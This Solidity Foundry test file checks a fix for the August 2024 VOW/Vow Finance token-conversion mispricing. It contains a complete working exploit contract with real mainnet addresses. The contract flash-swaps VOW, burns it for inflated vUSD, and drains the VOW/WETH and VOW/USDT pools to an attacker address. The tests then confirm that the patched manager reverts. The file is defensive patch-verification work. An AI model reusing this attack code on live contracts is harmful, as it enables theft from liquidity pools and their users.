// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the VOW / Vow Finance (Aug 2024) burn-and-mint mispricing.
//
// The fix (patch/fix.diff): VSCTokenManager.tokensReceivedVOW() checks the VOW->vUSD rate
// from usdRate against the reserves of the vUSD/VOW pool and reverts with
// "VOW rate above market" if the rate values VOW higher than the pool does.
// patch/runtime/<address>.hex is the patched source (patch/src/VSCTokenManager.sol)
// compiled with the on-chain contract's exact compiler settings, immutables carried over;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// anvil_state.json stores the attacker EOA with code 0x00 (a state-dump artifact; on
// mainnet it is a plain EOA). VOW/vUSD are ERC777 tokens that refuse to mint/send to
// unregistered contracts, so setUp() clears that byte, as the Playground bundle does.
//
// Run offline: _shared/run_poc.sh 2024-08-VOW_exp --match-path test/VOW_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IVOWTokenLike is IERC20Like {
    function usdRate(uint256) external view returns (uint256);
    function usdRateSetter() external view returns (address);
    function setUSDRate(uint256 numTokens, uint256 numUSD) external;
}

interface IWETHLike {
    function withdraw(uint256) external;
}

interface IUniPairV2Like {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function token0() external view returns (address);
}

address constant VOW_WETH_PAIR = 0x7FdEB46b3a0916630f36E886D675602b1007Fcbb;
address constant VUSD_VOW_PAIR = 0x97BE09f2523B39B835Da9EA3857CfA1D3C660cBb;
address constant VOW_USDT_PAIR = 0x1E49768714E438E789047f48FD386686a5707db2;
address constant VSC_TOKEN_MANAGER = 0x184497031808F2b6A2126886C712CC41f146E5dC;
address constant VOW = 0x1BBf25e71EC48B84d773809B4bA55B6F4bE946Fb;
address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant VUSD = 0x0fc6C0465C9739d4a42dAca22eB3b2CB0Eb9937A;
address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
address constant ATTACKER = 0x48de6bF9e301946b0a32b053804c61DC5f00c0c3;

/// The attack from test/VOW_exp.sol (testExploit + uniswapV2Call), moved into its own
/// contract so it can run against both versions. Same calls, same amounts.
contract VOWAttack {
    function run() external {
        uint256 vowBalance = IERC20Like(VOW).balanceOf(VOW_WETH_PAIR);
        IUniPairV2Like(VOW_WETH_PAIR).swap(vowBalance - 1, 0, address(this), hex"00");

        vowBalance = IERC20Like(VOW).balanceOf(address(this));
        IERC20Like(VOW).transfer(ATTACKER, vowBalance / 10);
        (uint112 reserve0, uint112 reserve1,) = IUniPairV2Like(VOW_WETH_PAIR).getReserves();
        vowBalance = IERC20Like(VOW).balanceOf(address(this));
        IERC20Like(VOW).transfer(VOW_WETH_PAIR, vowBalance / 2);

        uint256 amount0In = IERC20Like(VOW).balanceOf(VOW_WETH_PAIR) - reserve0;
        uint256 amount1Out = getAmount1Out(reserve0, reserve1, amount0In);
        IUniPairV2Like(VOW_WETH_PAIR).swap(0, amount1Out, address(this), hex"");
        IWETHLike(WETH).withdraw(amount1Out);
        (bool success,) = ATTACKER.call{value: amount1Out}("");
        require(success, "Fail to send eth");

        (reserve0, reserve1,) = IUniPairV2Like(VOW_USDT_PAIR).getReserves();
        IERC20Like(VOW).transfer(VOW_USDT_PAIR, IERC20Like(VOW).balanceOf(address(this)));
        amount0In = IERC20Like(VOW).balanceOf(VOW_USDT_PAIR) - reserve0;
        amount1Out = getAmount1Out(reserve0, reserve1, amount0In);
        IUniPairV2Like(VOW_USDT_PAIR).swap(0, amount1Out, address(this), hex"");
        (success,) = USDT.call(
            abi.encodeWithSignature("transfer(address,uint256)", ATTACKER, IERC20Like(USDT).balanceOf(address(this)))
        );
        require(success, "Fail to transfer USDT");
    }

    function uniswapV2Call(address sender, uint256 amount0, uint256, bytes calldata) external {
        require(msg.sender == VOW_WETH_PAIR, "not from pool");
        require(sender == address(this), "not from this contract");

        IERC20Like(VOW).transfer(ATTACKER, amount0);
        IERC20Like(VOW).transferFrom(ATTACKER, VSC_TOKEN_MANAGER, amount0); // burn VOW, mint vUSD

        uint256 vUSDBalance = IERC20Like(VUSD).balanceOf(ATTACKER);
        IERC20Like(VUSD).transferFrom(ATTACKER, address(this), vUSDBalance);
        (uint112 reserve0, uint112 reserve1,) = IUniPairV2Like(VUSD_VOW_PAIR).getReserves();
        IERC20Like(VUSD).transfer(VUSD_VOW_PAIR, vUSDBalance);

        uint256 amount0In = IERC20Like(VUSD).balanceOf(VUSD_VOW_PAIR) - reserve0;
        uint256 amount1Out = getAmount1Out(reserve0, reserve1, amount0In);
        IUniPairV2Like(VUSD_VOW_PAIR).swap(0, amount1Out, address(this), hex"");

        uint256 fee = amount0 * 3 / 997 + 1000;
        IERC20Like(VOW).transfer(VOW_WETH_PAIR, amount0 + fee);
    }

    function getAmount1Out(uint112 reserve0, uint112 reserve1, uint256 amount0In) private pure returns (uint256) {
        return reserve1 * 997 * amount0In / (1000 * reserve0 + 997 * amount0In);
    }

    receive() external payable {}
}

contract VOWPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x184497031808f2b6a2126886c712cc41f146e5dc.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 20_519_309 - 1);
        vm.etch(ATTACKER, ""); // state-dump artifact: the attacker is an EOA (see header)
        vm.label(VSC_TOKEN_MANAGER, "VSCTokenManager");
        vm.label(VOW, "VOW");
        vm.label(VUSD, "vUSD");
    }

    function _applyPatch() internal {
        vm.etch(VSC_TOKEN_MANAGER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttack() internal returns (VOWAttack attack) {
        attack = new VOWAttack();
        vm.startPrank(ATTACKER);
        IERC20Like(VOW).approve(address(attack), type(uint256).max);
        IERC20Like(VUSD).approve(address(attack), type(uint256).max);
        vm.stopPrank();
    }

    /// Control: the unpatched manager mints 100x vUSD and the pools are drained.
    function test_vulnerable_exploitDrainsPools() public {
        uint256 wethBefore = IERC20Like(WETH).balanceOf(VOW_WETH_PAIR);
        uint256 usdtBefore = IERC20Like(USDT).balanceOf(VOW_USDT_PAIR);
        uint256 ethBefore = ATTACKER.balance;

        VOWAttack attack = _deployAttack();
        attack.run();

        emit log_named_decimal_uint("vulnerable: attacker USDT", IERC20Like(USDT).balanceOf(ATTACKER), 6);
        emit log_named_decimal_uint("vulnerable: attacker ETH gained", ATTACKER.balance - ethBefore, 18);
        emit log_named_decimal_uint("vulnerable: attacker VOW", IERC20Like(VOW).balanceOf(ATTACKER), 18);
        emit log_named_decimal_uint("vulnerable: VOW/WETH pair WETH lost", wethBefore - IERC20Like(WETH).balanceOf(VOW_WETH_PAIR), 18);
        emit log_named_decimal_uint("vulnerable: VOW/USDT pair USDT lost", usdtBefore - IERC20Like(USDT).balanceOf(VOW_USDT_PAIR), 6);
        assertEq(IERC20Like(USDT).balanceOf(ATTACKER), 595_970_517_680, "attacker takes ~595,970 USDT");
        assertGt(ATTACKER.balance - ethBefore, 175 ether, "attacker takes ~175 ETH");
    }

    /// The patched manager: the same attack reverts and nothing leaves the pools.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 wethBefore = IERC20Like(WETH).balanceOf(VOW_WETH_PAIR);
        uint256 usdtBefore = IERC20Like(USDT).balanceOf(VOW_USDT_PAIR);
        uint256 vowInPoolBefore = IERC20Like(VOW).balanceOf(VUSD_VOW_PAIR);
        uint256 vusdSupplyBefore = IERC20Like(VUSD).totalSupply();
        uint256 ethBefore = ATTACKER.balance;

        VOWAttack attack = _deployAttack();
        vm.expectRevert(bytes("VOW rate above market"));
        attack.run();

        emit log_named_decimal_uint("patched: VOW/WETH pair WETH", IERC20Like(WETH).balanceOf(VOW_WETH_PAIR), 18);
        emit log_named_decimal_uint("patched: VOW/USDT pair USDT", IERC20Like(USDT).balanceOf(VOW_USDT_PAIR), 6);
        assertEq(IERC20Like(WETH).balanceOf(VOW_WETH_PAIR), wethBefore, "VOW/WETH keeps its WETH");
        assertEq(IERC20Like(USDT).balanceOf(VOW_USDT_PAIR), usdtBefore, "VOW/USDT keeps its USDT");
        assertEq(IERC20Like(VOW).balanceOf(VUSD_VOW_PAIR), vowInPoolBefore, "vUSD/VOW keeps its VOW");
        assertEq(IERC20Like(VUSD).totalSupply(), vusdSupplyBefore, "no vUSD minted");
        assertEq(IERC20Like(USDT).balanceOf(ATTACKER), 0, "attacker gets no USDT");
        assertEq(IERC20Like(VOW).balanceOf(ATTACKER), 0, "attacker gets no VOW");
        assertEq(ATTACKER.balance, ethBefore, "attacker gets no ETH");
    }

    /// With the misconfigured rate any conversion is refused, not only a large one.
    function test_patched_overMarketRateRejectedForAnyAmount() public {
        _applyPatch();
        assertEq(IUniPairV2Like(VUSD_VOW_PAIR).token0(), VUSD, "token0 of the pair is vUSD");
        address alice = makeAddr("alice");
        vm.prank(VOW_WETH_PAIR);
        IERC20Like(VOW).transfer(alice, 1_000e18);

        vm.prank(alice);
        vm.expectRevert(bytes("VOW rate above market"));
        IERC20Like(VOW).transfer(VSC_TOKEN_MANAGER, 1e18);
        assertEq(IERC20Like(VOW).balanceOf(alice), 1_000e18, "alice keeps her VOW");
    }

    /// An honest conversion at a market-consistent rate still burns VOW and mints vUSD.
    function test_patched_fairRateConversionStillMints() public {
        _applyPatch();
        // $0.33 per VOW, about the VOW/USDT pool price at the fork block (rate = [numTokens, numUSD]).
        vm.prank(IVOWTokenLike(VOW).usdRateSetter());
        IVOWTokenLike(VOW).setUSDRate(100, 33);

        address alice = makeAddr("alice");
        vm.prank(VOW_WETH_PAIR);
        IERC20Like(VOW).transfer(alice, 1_000e18);

        uint256 vowSupplyBefore = IERC20Like(VOW).totalSupply();
        uint256 vusdSupplyBefore = IERC20Like(VUSD).totalSupply();
        vm.prank(alice);
        IERC20Like(VOW).transfer(VSC_TOKEN_MANAGER, 1_000e18);

        emit log_named_decimal_uint("patched: alice vUSD for 1000 VOW at $0.33", IERC20Like(VUSD).balanceOf(alice), 18);
        assertEq(IERC20Like(VOW).balanceOf(alice), 0, "VOW sent");
        assertEq(IERC20Like(VUSD).balanceOf(alice), 330e18, "1000 VOW x 0.33 = 330 vUSD");
        assertEq(vowSupplyBefore - IERC20Like(VOW).totalSupply(), 1_000e18, "VOW burned");
        assertEq(IERC20Like(VUSD).totalSupply() - vusdSupplyBefore, 330e18, "vUSD minted");
    }
}
